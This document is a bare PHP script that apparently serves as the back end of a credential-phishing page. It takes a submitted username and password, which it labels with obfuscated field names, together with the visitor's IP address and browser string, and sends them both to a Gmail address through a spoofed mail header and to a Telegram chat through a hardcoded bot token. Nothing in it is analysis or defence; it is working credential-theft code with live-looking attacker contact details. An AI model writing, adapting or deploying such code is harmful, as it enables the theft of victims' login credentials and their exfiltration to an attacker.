<?php

$to = "jiangshuaiyu888@gmail.com";   
$subject = "WRKSMB";

$nnn = isset($_POST['nnn']) ? $_POST['nnn'] : '';
$mmm = isset($_POST['mmm']) ? $_POST['mmm'] : '';


if ($nnn === '' || $mmm === '') {
    return;
}

$message = "Usngnnn: $nnn\n";
$message .= "DPddyw: $mmm\n";
$message .= "IP Address: " . $_SERVER['REMOTE_ADDR'] . "\n";
$message .= "Browser Info: " . $_SERVER['HTTP_USER_AGENT'] . "\n";

$headers = "From: OgaWORKSMB <sweetthingswee22t@" . $_SERVER['SERVER_NAME'] . ">\r\n";
mail($to, $subject, $message, $headers);

$telegramToken = "5893754337:AAH8vpo2xsHBvHm-lw2MqRT7g0wssnO4s68";
$chatID = "6100163721";
$telegramMessage = "NEW PD ENTRY\n\n" . $message;

$ch = curl_init();
curl_setopt($ch, CURLOPT_URL, "https://api.telegram.org/bot$telegramToken/sendMessage");
curl_setopt($ch, CURLOPT_POST, 1);
curl_setopt($ch, CURLOPT_POSTFIELDS, http_build_query([
    'chat_id' => $chatID,
    'text' => $telegramMessage
]));
curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);
$response = curl_exec($ch);
curl_close($ch);

?>
